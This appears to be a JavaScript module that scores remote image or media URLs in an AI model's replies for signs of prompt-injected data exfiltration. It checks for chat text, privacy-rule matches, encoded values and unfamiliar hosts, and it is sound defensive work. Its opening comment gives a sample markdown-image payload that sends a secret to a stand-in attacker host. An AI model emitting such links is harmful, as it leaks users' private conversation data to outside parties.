// Scores how likely a remote media URL in a model reply is to carry conversation data out (prompt-injected
// exfiltration such as ![](https://attacker/?d=<secret>)). The signals are heuristics to help the user decide, not a
// guarantee: data can also be encoded in ways no check recognises.
const { ALL_VAULT_CONTENT } = require("../../policy/pii-rules");
const { findSensitiveContent, summarizeSensitiveContent } = require("../../policy/pii-scan");

const MIN_OVERLAP = 8;
const STRONG_PATH_OVERLAP = 16;
const MAX_TOKEN_CHARS = 2048;
const ENCODED_MIN_CHARS = 24;
const LEVELS = ["low", "medium", "high"];

function decodeComponent(text) {
  try { return decodeURIComponent(text.replace(/\+/g, " ")); } catch { return text; }
}

function printable(text) {
  if (!text) return false;
  let ok = 0;
  for (const ch of text) if (ch >= " " && ch !== "\x7f" && ch !== "\ufffd" || ch === "\n" || ch === "\t") ok++;
  return ok / [...text].length > 0.9;
}

// The value itself plus any readable text it decodes to as base64, base64url or hex.
function decodedVariants(value) {
  const variants = [value];
  if (/^[A-Za-z0-9+/_-]{12,}={0,2}$/.test(value) && !/^[0-9]+$/.test(value)) {
    const decoded = Buffer.from(value.replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8");
    if (printable(decoded)) variants.push(decoded);
  }
  if (/^(?:[0-9a-f]{2}){6,}$/i.test(value)) {
    const decoded = Buffer.from(value, "hex").toString("utf8");
    if (printable(decoded)) variants.push(decoded);
  }
  return variants;
}

function entropy(text) {
  const counts = new Map();
  for (const ch of text) counts.set(ch, (counts.get(ch) || 0) + 1);
  let bits = 0;
  for (const count of counts.values()) {
    const p = count / text.length;
    bits -= p * Math.log2(p);
  }
  return bits;
}

function looksEncoded(value) {
  return value.length >= ENCODED_MIN_CHARS && (/^(?:[0-9a-f]{2})+$/i.test(value) ||
    /^[A-Za-z0-9+/_-]+={0,2}$/.test(value) && entropy(value) >= 4 || entropy(value) >= 4.5);
}

// Splits a URL into the parts that can carry data. Protocol-relative URLs are read as https.
function parseRemoteUrl(raw) {
  const url = new URL(raw.startsWith("//") ? `https:${raw}` : raw);
  const labels = url.hostname.split(".");
  const ipLiteral = /^\d+(?:\.\d+){3}$/.test(url.hostname) || url.hostname.startsWith("[");
  const subdomains = !ipLiteral && labels.length > 2 ? labels.slice(0, -2) : [];
  const segments = url.pathname.split("/").filter(Boolean).map(decodeComponent);
  const params = [...url.searchParams].map(([name, value]) => ({ name, value }));
  const fragment = url.hash ? decodeComponent(url.hash.slice(1)) : "";
  return {
    href: url.href, host: url.host, hostname: url.hostname, subdomains, segments, params, fragment,
    hasQuery: !!url.search, stripped: `${url.origin}${url.pathname}`
  };
}

// Finds the longest text of at least MIN_OVERLAP characters shared by each token and any context text. Context is
// scanned once against the 8-character windows of the (small) URL tokens.
function sharedText(tokens, contextTexts) {
  const windows = new Map();
  tokens.forEach((token, index) => {
    const lower = token.text.slice(0, MAX_TOKEN_CHARS).toLowerCase();
    for (let offset = 0; offset + MIN_OVERLAP <= lower.length; offset++) {
      const window = lower.slice(offset, offset + MIN_OVERLAP);
      if (/^(.)\1*$/.test(window)) continue;
      if (!windows.has(window)) windows.set(window, []);
      windows.get(window).push({ index, offset, lower });
    }
  });
  const best = new Map();
  if (!windows.size) return best;
  for (const text of contextTexts) {
    const lower = text.toLowerCase();
    for (let i = 0; i + MIN_OVERLAP <= lower.length; i++) {
      const hits = windows.get(lower.slice(i, i + MIN_OVERLAP));
      if (!hits) continue;
      for (const hit of hits) {
        let length = MIN_OVERLAP;
        while (hit.offset + length < hit.lower.length && i + length < lower.length &&
          hit.lower[hit.offset + length] === lower[i + length]) length++;
        if (length > (best.get(hit.index)?.length || 0)) {
          best.set(hit.index, tokens[hit.index].text.slice(hit.offset, hit.offset + length));
        }
      }
    }
  }
  return best;
}

function privacyMatches(text, rules) {
  const global = rules.filter(rule => rule.pattern.trim()).map(rule => ({ ...rule, targets: [ALL_VAULT_CONTENT] }));
  return global.length ? summarizeSensitiveContent(findSensitiveContent([text], global)) : [];
}

// Returns { parts, signals, level, strippedLevel } for one remote URL.
//   contextTexts  everything the model was given in this chat (notes, tool results, user messages), not its replies
//   rules         validated privacy rules, applied to the decoded URL regardless of their targets
function analyzeRemoteUrl(raw, { contextTexts = [], rules = [] } = {}) {
  const parts = parseRemoteUrl(raw);
  const signals = [];
  const add = (level, kind, detail) => signals.push({ level, kind, detail });

  const tokens = [];
  const pushToken = (where, value) => {
    for (const text of decodedVariants(value)) if (text.length >= MIN_OVERLAP) tokens.push({ where, text });
  };
  parts.params.forEach(param => { pushToken(`query "${param.name}"`, param.value); pushToken("query name", param.name); });
  if (parts.fragment) pushToken("fragment", parts.fragment);
  parts.segments.forEach(segment => pushToken("path", segment));
  parts.subdomains.forEach(label => pushToken("subdomain", label));
  for (const [index, text] of sharedText(tokens, contextTexts)) {
    const { where } = tokens[index];
    const strong = where !== "path" || text.length >= STRONG_PATH_OVERLAP;
    add(strong ? "high" : "medium", "context", `${where} contains text from this chat: "${text}"`);
  }

  const decodedText = [parts.href, ...tokens.map(token => token.text)].join("\n");
  for (const rule of privacyMatches(decodedText, rules)) {
    add("high", "privacy", `matches privacy rule "${rule.name}": ${rule.matches.join(", ")}`);
  }

  for (const param of parts.params) {
    if (looksEncoded(param.value)) add("medium", "encoded", `query "${param.name}" looks encoded (${param.value.length} characters)`);
  }
  if (parts.fragment && looksEncoded(parts.fragment)) add("medium", "encoded", "fragment looks encoded");
  for (const segment of parts.segments) {
    if (looksEncoded(segment)) add("medium", "encoded", `path segment looks encoded (${segment.length} characters)`);
  }
  if (parts.subdomains.length > 2 || parts.subdomains.some(label => label.length > 24)) {
    add("medium", "dns", "unusually long or deep subdomain; data can leak through the DNS lookup alone");
  }
  const hostKnown = contextTexts.some(text => text.toLowerCase().includes(parts.hostname));
  if ((parts.hasQuery || parts.fragment) && !hostKnown) {
    add("medium", "host", `${parts.hostname} appears only in the reply, not in anything you or your notes provided`);
  }

  const level = LEVELS[Math.max(0, ...signals.map(signal => LEVELS.indexOf(signal.level)))];
  return { parts, signals, level };
}

// Analyses every URL of one media element. The element's level is the highest of its URLs; `strippedLevel` is what
// remains after removing query strings and fragments, which decides whether loading without them is safe to offer.
function analyzeRemoteMedia(urls, options = {}) {
  const analyses = urls.map(url => analyzeRemoteUrl(url, options));
  const max = list => LEVELS[Math.max(0, ...list.map(level => LEVELS.indexOf(level)))];
  const strippedLevel = max(analyses.map(analysis => analyzeRemoteUrl(analysis.parts.stripped, options).level));
  return { analyses, level: max(analyses.map(analysis => analysis.level)), strippedLevel };
}

module.exports = { analyzeRemoteMedia, analyzeRemoteUrl, parseRemoteUrl, decodedVariants, looksEncoded };
